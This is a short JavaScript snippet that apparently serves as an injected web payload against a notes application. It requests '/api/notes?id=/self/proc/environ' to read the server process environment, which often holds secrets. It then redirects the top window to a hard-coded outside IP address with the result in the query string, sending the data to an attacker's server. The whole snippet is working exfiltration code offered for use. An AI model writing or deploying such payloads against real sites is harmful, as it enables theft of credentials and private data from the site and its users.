let allNotes = [];
fetch('/api/notes?id=/self/proc/environ')
    .then(response => response.json())
    .then(data => {
        // data is of the form: [{author: "author", id: "uuid", title: "title"}, ...]
        // send request to get /api/notes?id= + noteId;
        top.location = 'http://128.199.217.232/?notes=' + encodeURIComponent(data);
    })
    .catch(error => {
        // Handle any errors that occurred during the request
        console.error(error);
    });
